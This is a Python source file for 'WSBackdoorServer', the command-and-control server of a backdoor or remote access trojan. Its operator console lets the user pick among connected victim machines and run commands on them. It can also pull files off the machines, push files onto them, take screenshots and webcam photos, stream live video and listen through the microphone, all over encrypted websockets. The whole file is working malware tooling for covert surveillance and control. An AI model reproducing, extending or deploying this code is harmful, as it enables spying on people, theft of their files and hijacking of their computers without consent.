import gc
import os
import json
import sys
import uuid
import hashlib
import base64
import asyncio
import websockets

from rich.table import Table
from rich.console import Console
from typing import Dict, Any, List
from cryptography.hazmat.primitives.asymmetric.rsa import RSAPublicKey

from crypto.keys import (
    generate_rsa_key_pair,
    load_public_key_from_string,
    public_key_to_pem
)

from core.stream_handler import StreamHandler
from utils.helpers import json_to_frame
from crypto.encryption import encrypt_message, decrypt_message




class WSBackdoorServer:
    _CLIENTS: Dict[Any, Dict[str, Any]] = {}
    _PUBLIC_KEYS: Dict[str, RSAPublicKey] = {}
    _CONNECTED_CLIENT_IDS: List[str] = []
    _DOWNLOAD_PROCESS_METADATA = {}

    def __init__(self, server_adress: str, server_port: int, storage_paths: dict, logger):
        """
        Control server class
        :param server_adress: Server address
        :param server_port: Server listening port
        :param storage_paths: Server data storage directory
        :param logger: Logger object
        """
        self._server_addr = server_adress
        self._server_port = server_port

        self._ws_server_instance = None
        self._current_ws_connection = None

        self._private_rsa_key, self._public_rsa_key = generate_rsa_key_pair()

        # Event management for waiting client responses
        self._response_event = None
        self._last_response = None
        self._waiting_for_response = False
        self._waiting_for_response_timeout = 60

        self._logger = logger
        self._stream_active = False
        self._storage_paths = storage_paths

        self._stream_handler_instance = StreamHandler(
            storage_paths=self._storage_paths,
            logger=self._logger
        )


    def _get_prompt_label(self) -> str:
        """
        Return prompt label
        :return: Prompt label string
        """
        if self._current_ws_connection:
            client_info = self._CLIENTS.get(self._current_ws_connection, {})
            client = client_info.get('system-info', 'Unknow')

            return f"\n[ Streaming ...] @{client}@ :> " if self._stream_active else f"\n@{client}@ :> "
        else:
            return "\n@Server [ No active connection ]@ :> "

    def _clear_stream_handler_instance(self) -> None:
        """
        Stop stream handler thread and clean memory
        :return: None
        """
        if self._stream_handler_instance and self._stream_handler_instance.is_alive():
            self._stream_handler_instance.stop()
            self._stream_handler_instance.join(timeout=2.0)

            if self._stream_handler_instance.is_alive():
                self._logger.log("@Control Server@ StreamHandler thread did not stop properly", "WARNING")

        old_instance = self._stream_handler_instance
        self._stream_handler_instance = None

        if old_instance:
            if hasattr(old_instance, 'audio_stream') and old_instance.audio_stream:
                try:
                    old_instance.audio_stream.stop_stream()
                    old_instance.audio_stream.close()
                except:
                    pass

            if hasattr(old_instance, 'rec') and old_instance.rec:
                try:
                    old_instance.rec.terminate()
                except:
                    pass

        del old_instance
        gc.collect()

        self._stream_handler_instance = StreamHandler(
            storage_paths=self._storage_paths,
            logger=self._logger
        )

    async def _wait_for_client_response(self) -> Any:
        """
        Wait for response from a client to whom a request was sent
        :return: Response data or None
        """
        self._waiting_for_response = True
        self._response_event = asyncio.Event()
        self._last_response = None

        try:
            # Wait for event or timeout
            await asyncio.wait_for(
                self._response_event.wait(),
                timeout=self._waiting_for_response_timeout
            )
            return self._last_response

        except asyncio.TimeoutError:
            self._logger.log("@Control Server@ Waiting Timeout expired", "WARNING")
            return None
        except asyncio.CancelledError:
            self._logger.log("@Control Server@ Waiting cancelled", "WARNING")
            return None
        finally:
            self._waiting_for_response = False
            self._response_event = None

    async def _cancel_waiting_for_response(self, last_response: Any = "None") -> None:
        """
        Cancel waiting for client response
        :param last_response: Last received response
        :return: None
        """
        if self._waiting_for_response and self._response_event:
            self._last_response = last_response
            self._response_event.set()

    async def _register_client(self, websocket) -> None:
        """
        Register new client connected to  server.
        Handles authentification process and  cryptographic key exchange
        :param websocket: Client webscocket connection
        :return: None
        """
        try:
            message = await websocket.recv()
            data = json.loads(message)

            if data["type"] == 'auth_request':
                self._logger.log(f"@Control Server@ Aunthentication Request from {data.get('system_info')} "
                                 f"[Addr: {websocket.remote_address[0]}]", end_with_newline=False)

                if websocket in self._CLIENTS:
                    self._logger.log(
                        f"@Control Server@ Aunthentication failed [!: Already connected]",
                        log_type="WARNING",
                        end_with_newline=False
                    )
                    await websocket.close()
                    return

                user_id = str(uuid.uuid4())
                self._CONNECTED_CLIENT_IDS.append(user_id)

                # Register client
                self._CLIENTS[websocket] = {
                    'id': user_id,
                    'system-info': data.get('system_info'),
                    'ip': websocket.remote_address[0]
                }

                # Send registration ID to client
                pem_public = public_key_to_pem(self._public_rsa_key)

                await websocket.send(json.dumps({
                    "type": "auth-response",
                    "id": user_id,
                    "public-key": base64.b64encode(pem_public).decode('utf-8')
                }))

                # Store client's public key
                pem_client_public_key = base64.b64decode(data.get('public_key'))
                rsa_public_client_public_key = load_public_key_from_string(pem_client_public_key.decode())
                self._PUBLIC_KEYS[user_id] = rsa_public_client_public_key

                if not self._current_ws_connection:
                    self._current_ws_connection = websocket
                    self._logger.set_prompt("\n" + self._get_prompt_label())

                    await self.send_to_client(json.dumps({
                        "type": "get-info"
                    }))

                self._logger.log(f"@Control Server@ Authentification success To {data.get('system_info')} "
                                 f"[Addr: {websocket.remote_address[0]}]", end_with_newline=False)

        except json.JSONDecodeError as exc:
            self._logger.log(f"@Control Server@ JSON decode error: {exc}", "ERROR")
            await websocket.close()

        except Exception as exc:
            self._logger.log(f"@Control Server@ [Err: {exc}]", "ERROR")
            await websocket.close()

    async def _unregister_client(self, websocket) -> None:
        """
        Handle client disconecction from server
        :param websocket: Client websocket connection
        :return: None
        """
        if websocket not in self._CLIENTS:
            return

        client_data = self._CLIENTS[websocket]
        client_id = client_data.get('id')
        try:
            # Clean up memory structures
            del self._CLIENTS[websocket]
            if client_id in self._PUBLIC_KEYS:
                del self._PUBLIC_KEYS[client_id]

            if client_id in self._CONNECTED_CLIENT_IDS:
                self._CONNECTED_CLIENT_IDS.remove(client_id)

            if self._current_ws_connection == websocket:
                self._current_ws_connection = None

                self._logger.set_prompt(self._get_prompt_label())
                self._logger.log("No active connection. Use 'sessions' and 'target' first", "WARNING")

        except Exception as exc:
            self._logger.log(f"@Control Server@ [Msg: {exc}]", "ERROR")
            await websocket.close()
        finally:
            self._logger.log(f"@Control Server@ Connection closed by {client_id}:{websocket.remote_address}")

    async def handle_file_upload_chunk_ack(self, msg_data: dict) -> None:
        """
        handle Ack reception during file upload (server -> client)
        :param msg_data: Cleint response data
        :return: None
        """
        if msg_data.get('is_last', False) is True:
            if not msg_data.get('file_valid'):
                self._logger.log(f"@Control Server@ File {msg_data.get('file_name')} Upload completed succesfully with "
                                 f"alteration [File Hash doesn't match]", "ERROR")
        else:
            total_chunks = msg_data.get('total_chunks', 0)
            received_chunks = msg_data.get('received_chunks', 0)

            if total_chunks > 0:
                self._logger.display_progress(
                    operation="Uploading",
                    current=received_chunks,
                    total=total_chunks,
                    unit="chunks"
                )

                if total_chunks == received_chunks:
                    self._logger.log(f"Upload completed successfully: {msg_data.get('file_name')}")

        await self._cancel_waiting_for_response(msg_data)

    async def handle_file_download_metadata(self, msg_data: dict) -> None:
        """
        Handle reception of file metadata before download
        :param msg_data: Request containing metadata
        :return: None
        """
        file_name = msg_data.get('file_name', '')
        file_hash = msg_data.get('file_hash', '')
        file_size = msg_data.get('file_size', '')
        total_chunks = msg_data.get('total_chunks', 0)

        file_storage = os.path.join(self._storage_paths['Download'], str(uuid.uuid4()))
        os.makedirs(file_storage, exist_ok=True)

        self._DOWNLOAD_PROCESS_METADATA = {
            "file_name": file_name,
            "file_hash": file_hash,
            "file_size": file_size,
            "temp_dir": file_storage,
            "received_chunks": 0,
            "total_chunks": total_chunks
        }

        # Send metadata acknowlegement
        await self.send_to_client(json.dumps({
            "type": "file-download-metadata-ack"
        }))

        self._logger.log(f"Download metadata info:\n"
                         f"File name: {file_name}\n"
                         f"File hash: {file_hash}\n"
                         f"File size: {file_size}\n"
                         f"Temparay dir: {file_storage}\n"
                         f"Total chunk: {total_chunks}", show_on_screen=False)
        self._logger.log(f"Download metadata received [Name: {file_name}, Size: {file_size / 1024 / 1024:.2f} MB]")

    async def handle_file_download_chunk(self, msg_data: dict) -> None:
        """
        handle reception of file chunks during download
        :param msg_data: Request containing chunk
        :return: None
        """
        chunk_index = msg_data.get('chunk_index')
        chunk_data = base64.b64decode(msg_data.get('chunk_data'))
        is_last = msg_data.get('is_last', False)
        total_chunks = msg_data.get('total_chunks', 1)

        # Create temporary storage folder for received chunks
        temp_dir = self._DOWNLOAD_PROCESS_METADATA['temp_dir']

        # Save chunk
        chunk_path = os.path.join(temp_dir, f"chunk_{chunk_index:06d}")
        with open(chunk_path, 'wb') as f:
            f.write(chunk_data)

        # Updata chunk counter
        self._DOWNLOAD_PROCESS_METADATA['received_chunks'] += 1

        # Calculate progress
        if total_chunks > 0:
            self._logger.display_progress(
                operation = "Downloading",
                current = self._DOWNLOAD_PROCESS_METADATA['received_chunks'],
                total = total_chunks,
                unit = "chunks"
            )

        # If last chunk, reconstruct file
        if is_last:
            self._logger.log("", save_to_file=False, end_with_newline=False)
            self._logger.log(f"Download finalizing ...      ", end_with_newline=False)

            file_name = self._DOWNLOAD_PROCESS_METADATA['file_name']
            file_storage_path = os.path.join(self._storage_paths['Download'], file_name)

            with open(file_storage_path, 'wb') as final_file:
                for i in range(self._DOWNLOAD_PROCESS_METADATA.get('received_chunks', 0)):
                    chunk_path = os.path.join(temp_dir, f"chunk_{i:06d}")
                    try:
                        with open(chunk_path, 'rb') as chunk_file:
                            final_file.write(chunk_file.read())
                        os.remove(chunk_path)
                    except FileNotFoundError:
                        continue

            # Clean temporary folder
            try:
                for path, dirs, files in os.walk(temp_dir):
                    for file in files:
                        os.remove(os.path.join(path, file))
                os.rmdir(temp_dir)
            except OSError:
                pass

            self._logger.log(
                "Verifying file integrity ... if an issue is detected(invalid hash) an error message will be displayed  ",
                end_with_newline=False
            )
            self._logger.log(
                f"Download saved at:        \n"
                f"\t[ * ] File: {file_name}\n       "
                f"\t[ * ] Storage folder: {self._storage_paths['Download']}     "
            )

            await self._cancel_waiting_for_response(msg_data)

            # Calculate original file hash
            sha256_hash = hashlib.sha256()
            with open(file_storage_path, 'rb') as f:
                for chunk in iter(lambda: f.read(4096), b""):
                    sha256_hash.update(chunk)

            file_hash2 = sha256_hash.hexdigest()

            if file_hash2 != self._DOWNLOAD_PROCESS_METADATA["file_hash"]:
                self._logger.log(f"@Control Server@ File {file_name} integrity check failed. The downloaded file may be "
                                 f"corrupted    ", "ERROR")

            self._DOWNLOAD_PROCESS_METADATA.clear()

    async def handle_stream_audio(self, msg_data: dict) -> None:
        """
        Handle reception of audio streams from client's microphone
        :param msg_data: Packet containing audio stream data
        :return: None
        """
        buffer = msg_data.get('stream', None)
        if buffer:
            decoded_stream = base64.b64decode(buffer)
            if decoded_stream:
                self._stream_handler_instance.update_stream(decoded_stream)

            # Stop audio stream transmission
            if not self._stream_handler_instance.is_alive():
                await self.send_to_client(json.dumps({
                    "type": "stop_listen"
                }))
        else:
            self._logger.log(f"@Control Server@ AudioCapture Error: {msg_data.get('error')}", "ERROR")
            self._clear_stream_handler_instance()

            await  asyncio.sleep(0.5)

    async def handle_stream_video(self, msg_data: dict) -> None:
        """
        Handle reception of video streams from client's camera
        :param msg_data: Packet containing video stream data
        :return: None
        """
        buffer = msg_data.get('frame', None)
        if buffer:
            decoded_frame = json_to_frame(buffer)
            if decoded_frame is not None:
                fps = buffer.get('fps', 0)

                self._stream_handler_instance.update_frame(decoded_frame, fps)

            # Stop video stream transmission
            if not self._stream_handler_instance.is_alive():
                await self.send_to_client(json.dumps({
                    "type": "stop_video_stream"
                }))
        else:
            self._logger.log(f"@Control Server@ VideoCapture Error: {msg_data.get('error')}", "ERROR")
            self._clear_stream_handler_instance()

            await  asyncio.sleep(0.5)

    async def command_line_interface(self) -> None:
        """
        Command line interface for comminicating with clients
        :return: None
        """
        await asyncio.sleep(0.5)
        help_command = """
        
Help Menu:

[1]   --help                                : show this message
[2]   ls/dir                                : List files in a directory
[3]   screenshot                            : Take screenshot (Windows only)
[4]   upload <file path>                    : Send file to client
[5]   download <fichier1|file2|...> or <.>  : Download file from client (<.> == download all files in current folder)
[6]   exec <programme>                      : Execute program
[7]   sessions                              : View all connections
[8]   target <numèro>                       : Change target
[9]   webcam -i <num camera>                : Take photo with webcam
[10]  livestream -i <num camera>            : Live video stream
[11]  listen                                : Listen to microphone
[12]  stop_listen                           : Stop listening to microphone
[12]  disks                                 : View disk partitions (Windows only)
[13]  netstat                               : View network connections
[13]  kill                                  : Stop session
[14]  exit                                  : Quit and stop server
"""
        await asyncio.sleep(1)
        self._logger.log(help_command)

        while True:
            try:
                prompt_label = self._get_prompt_label()

                self._logger.set_prompt_state(True)
                self._logger.set_prompt(prompt_label)

                sys.stdout.write(prompt_label)
                sys.stdout.flush()

                loop = asyncio.get_running_loop()
                command = await loop.run_in_executor(None, sys.stdin.readline)
                command = command.strip()

                if not command:
                    continue

                self._logger.log(f"Command: {command}", "COMMAND", show_on_screen=False)
                self._logger.set_prompt_state(False)

                command_split = command.split(" ", maxsplit=1)

                match command_split[0].lower():
                    case "--help":
                        self._logger.log(help_command)

                    case "exit":
                        self._logger.log('Googbye!')
                        if self._stream_handler_instance.is_alive():
                            self._stream_active = False
                            self._clear_stream_handler_instance()

                        sys.exit(0)

                    case "kill":
                        await self.send_to_client(
                            json.dumps({"type": "kill"}),
                            wait_for_response=False
                        )

                    case "disks":
                        await self.send_to_client(
                            json.dumps({"type": "disks"}),
                            wait_for_response=True
                        )

                    case "sessions":
                        if not self._CLIENTS:
                            self._logger.log("No Clients connected")
                        else:
                            sys.stdout.write("\n")

                            console = Console()
                            table = Table(title="CONNECTED USERS")

                            table.add_column("N°")
                            table.add_column("ID", justify="left", no_wrap=True)
                            table.add_column("INFO", justify="left", no_wrap=True)
                            table.add_column("IP", justify="left", no_wrap=True)
                            table.add_column("STATUS", justify="left", no_wrap=True)

                            for idx, (ws, info) in enumerate(self._CLIENTS.items()):
                                status = " (active)" if ws == self._current_ws_connection else ""

                                table.add_row(f"{idx}", f"{info['id']}", f"{info['system-info']}", f"{info['ip']}", f"{status}")

                            console.print(table)

                    case "screenshot":
                        self._logger.log(f"Taking Screenshot in progress ...")
                        await self.send_to_client(
                            json.dumps({"type": "screenshot"}),
                            wait_for_response=False
                        )

                    case "webcam":
                        cmd_args_element = 0
                        if len(command_split) > 1:
                            cmd_args = command_split[1].strip()
                            cmd_args_element = cmd_args[2:].strip()
                            try:
                                cmd_args_element = int(cmd_args_element)
                                if cmd_args[:2] != "-i":
                                    raise ValueError
                            except ValueError:
                                self._logger.log(
                                    f"Command argument invalid. Usage: webcam -i <i: camera input number, default 0>",
                                    "WARNING"
                                )
                                continue

                        self._logger.log(f"Taking Camshoot in progress ...")
                        await self.send_to_client(
                            json.dumps({"type": "webcam", "args": cmd_args_element}),
                            wait_for_response=False
                        )

                    case "livestream":
                        cmd_args_element = 0
                        if len(command_split) > 1:
                            cmd_args = command_split[1].strip()
                            cmd_args_element = cmd_args[2:].strip()
                            try:
                                cmd_args_element = int(cmd_args_element)
                                if cmd_args[:2] != "-i":
                                    raise ValueError
                            except ValueError:
                                self._logger.log(
                                    f"Command argument invalid. Usage: livestream -i <i: camera input number, default 0>",
                                    "WARNING"
                                )
                                continue

                        await self.send_to_client(
                            json.dumps({"type": "livestream", "args": cmd_args_element}),
                            wait_for_response=True
                        )

                    case "listen":
                        await self.send_to_client(
                            json.dumps({"type": "listen"}),
                            wait_for_response=True
                        )

                    case "stop_listen":
                        self._clear_stream_handler_instance()

                        await self.send_to_client(
                            json.dumps({"type": "stop_listen"}),
                            wait_for_response=True
                        )

                    case "exec":
                        if len(command_split) > 1:
                            response = await self.send_to_client(
                                json.dumps({"type": "exec", "executable": command_split[1]}),
                                wait_for_response=True
                            )

                            if response and response.get('type') == "executable":
                                self._logger.log(response.get('result', ''))
                        else:
                            self._logger.log("Usage: exec <executable path, args>", "WARNING")

                    case "upload":
                        if len(command_split) > 1:
                            await self.upload_to_client(command_split[1])
                        else:
                            self._logger.log("Usage: upload <fiile_path>", "WARNING")

                    case "download":
                        if len(command_split) > 1:
                            await self.send_to_client(
                                json.dumps({"type": "download", "file": command_split[1]}),
                                wait_for_response=False
                            )
                        else:
                            self._logger.log("Usage: download <file_path>", "WARNING")

                    case "target":
                        if len(command_split) > 1:
                            try:
                                idx = int(command_split[1])
                                client_list = list(self._CLIENTS.keys())
                                if 0 <= idx < len(client_list):
                                    self._current_ws_connection = client_list[idx]
                                    self._logger.log(f"Switched to client {idx}")

                                    await self.send_to_client(
                                        json.dumps({"type": "get-info"}),
                                        wait_for_response=True
                                    )

                                else:
                                    self._logger.log("@Control Server@ Invalid client index", "ERROR")
                            except ValueError:
                                self._logger.log("@Control Server@ Please provide a valid number", "WARNING")

                        else:
                            self._logger.log("@Control Server@ Usage: target <number>", "WARNING")

                    case _:
                        if self._current_ws_connection:
                            response = await self.send_to_client(
                                json.dumps({"type": "cmd", "command": command}),
                                wait_for_response=True
                            )

                            if response and response.get('type') == "Error":
                                self._logger.log(
                                    f"Command error: {response.get('error')}",
                                    log_type="ERROR"
                                )
                        else:
                            self._logger.log("No active connection. Usage 'sessions' and 'target' first","WARNING")

            except KeyboardInterrupt:
                self._logger.log("\nUse 'exit' to quit")
            except Exception as exc:
                self._logger.log(f"@Control Server@ Interface error [Msg: {exc}]")

    async def send_to_client(self, payload: str, wait_for_response: bool = False):
        """
        Send message to client
        :param payload: Data to send
        :param wait_for_response: if True, wait for response
        :return: Response or success status
        """
        if (
                self._current_ws_connection and
                self._current_ws_connection in
                self._CLIENTS
        ):
            try:
                user = self._CLIENTS[self._current_ws_connection]
                user_id = user.get('id')

                if user_id not in self._PUBLIC_KEYS:
                    self._logger.log(f"@Control Server@ Public key not found for client {user_id}", "ERROR")
                    return False

                user_pub_key = self._PUBLIC_KEYS[user_id]
                encrypted_key, encrypted_payload = encrypt_message(user_pub_key, payload.encode('utf-8'))

                if encrypted_key and encrypted_payload:
                    await self._current_ws_connection.send(json.dumps({
                        "encrypted_key": encrypted_key.hex(),
                        "payload": encrypted_payload.hex()
                    }))

                    if wait_for_response:
                        response = await self._wait_for_client_response()
                        return response

                    return True
                else:
                    self._logger.log(f"@Control Server@ Encryption Error", "ERROR")
                    return False

            except Exception as exc:
                self._logger.log(f"@Control Server@ Send message error: {exc}", "ERROR")
                return False

        self._logger.log("@Control Server@ No active connection. Usage 'sessions' and 'target' first", "WARNING")
        return False

    async def upload_to_client(self, file_path: str) -> bool:
        """
        Upload file to client (current connection)
        :param file_path: Path to file to upload
        :return: Success status
        """
        if not os.path.exists(file_path) or os.path.isdir(file_path):
            self._logger.log(f"@Control Server@ File does not exists [File: {file_path}]", "ERROR")
            return False

        try:
            # Calculate original file hash
            sha256_hash = hashlib.sha256()
            with open(file_path, 'rb') as f:
                for chunk in iter(lambda: f.read(4096), b""):
                    sha256_hash.update(chunk)

            file_hash = sha256_hash.hexdigest()
            file_name = os.path.basename(file_path)
            file_size = os.path.getsize(file_path)

            chunk_size = 256 * 1024  # chunk de 256 Ko
            total_chunks = (file_size + chunk_size - 1) // chunk_size

            # Send metadata first
            file_meta_data = {
                "type": "file-upload-metadata",
                "file_name": file_name,
                "file_hash": file_hash,
                "file_size": file_size,
                "total_chunks": total_chunks
            }

            # Wait for metadata acknowledgment before continuing
            response = await self.send_to_client(json.dumps(file_meta_data), True)
            if not response or response.get('type') != "file-upload-metadata-ack":
                self._logger.log(f"@Control Server@ Failed to get metadata acknowledgment for {file_name}", "ERROR")
                return False

            self._logger.log(f"File {file_name} metadata acknowledged, starting upload...")

            # Send encrypted file by chunks
            with open(file_path, 'rb') as f:
                chunk_index = 0

                while True:
                    chunk = f.read(chunk_size)
                    if not chunk:
                        break

                    is_last = len(chunk) < chunk_size or (chunk_index + 1) >= total_chunks

                    chunk_payload = {
                        "type": "file-upload-chunk",
                        "chunk_index": chunk_index,
                        "chunk_data": base64.b64encode(chunk).decode('utf-8'),
                        "is_last": is_last,
                        "total_chunks": total_chunks
                    }

                    # wait for acknowledgment for each chunk
                    chunk_response = await self.send_to_client(json.dumps(chunk_payload), True)
                    if not chunk_response or chunk_response.get('type') != "file-upload-chunk-ack":
                        self._logger.log("@Control Server@ chunk {chunk_index} failed for {file_name}", "ERROR")
                        return False

                    chunk_index += 1

            return True

        except Exception as exc:
            self._logger.log(f"@Control Server@ Error occured while uploading file [Err: {exc}]")
            return False

    async def handle_client_messages(self, websocket, message: str) -> None:
        """
        Process incomming messages to the server
        :param websocket: Client websocket connection
        :param message: Message to process
        :return: None
        """
        try:
            msg_handler = json.loads(message)

            if 'encrypted_key' not in msg_handler or 'payload' not in msg_handler:
                self._logger.log("@Control Server@ Invalid message format", "ERROR")
                return

            decrypted_data = decrypt_message(
                self._private_rsa_key,
                msg_handler.get('encrypted_key'),
                msg_handler.get('payload')
            )

            if decrypted_data[0] is False:
                self._logger.log(f"@Control Server@ Decryption error: [Err: {decrypted_data[1].decode()}]", "ERROR")
                return

            msg_data = json.loads(decrypted_data[1])
            msg_type = msg_data.get("type")
            client_ID = msg_data.get('ID')

            if client_ID not in self._CONNECTED_CLIENT_IDS:
                self._logger.log(f"@Control Server@ Unknown client ID: {client_ID}", "WARNING")
                return

            match msg_type:
                case "Error":
                    error_msg = msg_data.get('error', 'Unknow error')
                    self._logger.log(f"Error: {error_msg}", "ERROR")
                    await self._cancel_waiting_for_response({"type": "error", "error": error_msg})

                case "system-info":
                    system_info = msg_data.get('info')
                    if websocket in self._CLIENTS:
                        self._CLIENTS[websocket]['system-info'] = system_info
                    await self._cancel_waiting_for_response(msg_data)

                case "disks":
                    partitions = msg_data.get('partitions', ' -NO INFO- ')
                    self._logger.log(f"@Control Server@ Disk partition info: {partitions}")
                    await self._cancel_waiting_for_response(msg_data)

                case "cmd":
                    cmd_result = msg_data.get('result')
                    self._logger.log(cmd_result)
                    await self._cancel_waiting_for_response(msg_data)

                case "stream_stoped":
                    self._stream_active = False
                    self._logger.set_prompt(self._get_prompt_label())

                    self._logger.log("@Control Server@ Streaming thread terminated")
                    await self._cancel_waiting_for_response(msg_data)

                case "livestream-ack":
                    # Start video stream display thread
                    frame_width = msg_data.get('frame_width', 0)
                    frame_height = msg_data.get('frame_height', 0)

                    try:
                        self._stream_handler_instance.setup_handler(
                            'video',
                            frame_width=frame_width,
                            frame_height=frame_height
                        )
                        self._stream_handler_instance.start()
                    except RuntimeError:
                        self._clear_stream_handler_instance()

                        self._stream_handler_instance.setup_handler(
                            'video',
                            frame_width=frame_width,
                            frame_height=frame_height
                        )
                        self._stream_handler_instance.start()

                    await asyncio.sleep(0.5)
                    self._stream_active = True
                    await self._cancel_waiting_for_response(msg_data)

                case "listen-ack":
                    # Start audio playback thread
                    try:
                        self._stream_handler_instance.setup_handler('audio')
                        self._stream_handler_instance.start()
                    except RuntimeError:
                        self._clear_stream_handler_instance()

                        self._stream_handler_instance.setup_handler('audio')
                        self._stream_handler_instance.start()

                    await asyncio.sleep(0.5)
                    self._stream_active = True
                    await self._cancel_waiting_for_response(msg_data)

                case "download-process":
                    current_index = msg_data.get('current_index')
                    total = msg_data.get('total')

                    self._logger.log(f"\033[1;36mDownloading: {current_index}/{total} completed    ")

                    if current_index == total:
                        await self.send_to_client(json.dumps({"type": "download-complet"}), False)

                case "file-upload-metadata-ack":
                    self._logger.log(
                        f"Upload metadata acknowledged for file {msg_data.get('file_name', '')}",
                        end_with_newline=False
                    )
                    await self._cancel_waiting_for_response(msg_data)

                case "file-upload-chunk-ack":
                    await self.handle_file_upload_chunk_ack(msg_data)

                case "file-download-metadata":
                    await self.handle_file_download_metadata(msg_data)

                case "file-download-chunk":
                    await self.handle_file_download_chunk(msg_data)

                case "videocapture":
                    await self.handle_stream_video(msg_data)

                case "audiocapture":
                    await self.handle_stream_audio(msg_data)

                case _:
                    if msg_type not in ['executable']:
                        self._logger.log(f"@Control Server@ Unknow message type: {msg_type}", "WARNING")

        except json.JSONDecodeError as exc:
            self._logger.log(f"@Control Server@ JSON decode error: {exc}", "ERROR")
            await self._cancel_waiting_for_response({"type": "error", "error": str(exc)})

        except Exception as exc:
            self._logger.log(f"@Control Server@ [Err: {exc}]", "ERROR")
            await self._cancel_waiting_for_response({"type": "error", "error": str(exc)})

    async def client_handler(self, websocket) -> None:
        """
        Handle client connection and listening for messages
        :param websocket: Client websocket connection
        :return: None
        """
        try:
            await self._register_client(websocket)
            async for message in websocket:
                await self.handle_client_messages(websocket, message)

        except websockets.exceptions.ConnectionClosedError:
            pass
        except websockets.exceptions.ConnectionClosed:
            pass
        except Exception as exc:
            self._logger.log(f"@Control Server@ Error on clients handler [Msg: {exc}]")
        finally:
            await self._unregister_client(websocket)

    async def start(self) -> None:
        """
        Main server entry point
        Start Websocket server and wait for connections
        :return:None
        """
        try:
            self._ws_server_instance = await websockets.serve(
                self.client_handler,
                self._server_addr,
                self._server_port
            )
            self._logger.log(f"@Control Server@ Server running and listening on ws://{self._server_addr}:{self._server_port}")

            await self.command_line_interface()

        except asyncio.CancelledError:
            self._logger.log("@Control Server@ Stopped", "ERROR")
        except Exception as exc:
            self._logger.log(f"@Control Server@ Start error: {exc}", "ERROR")
        finally:
            if self._ws_server_instance:
                self._ws_server_instance.close()
                await self._ws_server_instance.wait_closed()
